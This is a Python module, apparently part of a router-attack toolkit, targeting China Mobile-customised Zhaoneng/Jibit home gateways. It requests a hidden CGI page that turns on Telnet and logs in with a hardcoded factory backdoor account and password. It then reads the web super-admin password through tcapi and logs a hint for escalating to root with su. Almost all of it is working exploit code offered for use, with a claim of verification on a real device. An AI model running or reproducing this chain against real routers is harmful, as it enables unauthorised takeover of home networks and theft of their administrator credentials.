# -*- coding: utf-8 -*-
"""兆能 / 吉比特（中国移动定制）引擎 —— Boa + getGateHide.cgi 体系。

真机验证：ZN-N11（2026-12-03）。
流程：
  1. GET /cgi-bin/getGateHide.cgi → 页面含 "Family GateWay"，同时开启 Telnet
  2. Telnet CMCCAdmin / s2@We3%Dc#（兆能新版固件通用固定口令）
  3. /userfs/bin/tcapi get Account_Entry0 web_passwd → Web 超管口令
提权需手工 su cmccadmin（口令即上面的 web_passwd），本模块不自动改设备配置。
"""
import socket
import time

from .core import Http, Telnet, log

GATE_PATH = "/cgi-bin/getGateHide.cgi"
TELNET_USER = "CMCCAdmin"
TELNET_PW = "s2@We3%Dc#"
WEB_PWD_CMD = "/userfs/bin/tcapi get Account_Entry0 web_passwd"


def tcp_open(host, port, timeout=2):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except Exception:
        return False
    finally:
        s.close()


def _first_value(text):
    """Telnet.run() 的行尾可能残留 '$ echo'，只取第一条有效输出。"""
    for line in (text or "").splitlines():
        s = line.strip()
        if not s or s.startswith(("$ ", "# ")) or s == "echo":
            continue
        return s
    return ""


def sniff(host, web_port=80, timeout=8):
    """读闸门页指纹，返回是否命中兆能固件。"""
    base = "http://%s:%d" % (host, web_port)
    try:
        body, st = Http(base, timeout).get(GATE_PATH)
    except Exception as e:
        log("WARN", "闸门页探测失败：%s" % e)
        return False
    if st == 200 and "Family GateWay" in body:
        log("DATA", "闸门页 → Family GateWay（兆能/吉比特固件）")
        return True
    log("DEBUG", "闸门页 → HTTP %s，未命中" % st)
    return False


def open_telnet(host, web_port=80, timeout=8, wait=3):
    """访问闸门页开 Telnet，等待 23 端口监听。"""
    if not sniff(host, web_port, timeout):
        return False
    for _ in range(wait):
        if tcp_open(host, 23):
            log("PROBE", "TCP 23/%s → open" % host)
            return True
        time.sleep(1)
    log("WARN", "闸门页已访问，但 TCP 23 未监听")
    return False


def run(host, web_port=80, timeout=8):
    """开 Telnet → 登录 → 读 Web 超管凭据。返回 (账号, 口令) 或 None。"""
    if not open_telnet(host, web_port, timeout):
        return None
    try:
        t = Telnet(host, 23, timeout)
    except Exception as e:
        log("WARN", "Telnet 连接失败：%s" % e)
        return None
    try:
        if not t.login(TELNET_USER, [TELNET_PW], timeout):
            log("WARN", "Telnet 登录失败：%s / ******" % TELNET_USER)
            return None
        log("AUTH", "Telnet 登录成功（%s）" % TELNET_USER)
        pwd = _first_value(t.run(WEB_PWD_CMD, timeout + 4))
        if not pwd or "not found" in pwd:
            log("WARN", "未读到 web_passwd")
            return None
        log("HINT", "提权：su cmccadmin（口令即读到的 Web 超管口令），提示符 $ → # 即 root")
        return "CMCCAdmin", pwd
    except Exception as e:
        log("WARN", "兆能流程异常：%s" % e)
        return None
    finally:
        t.close()
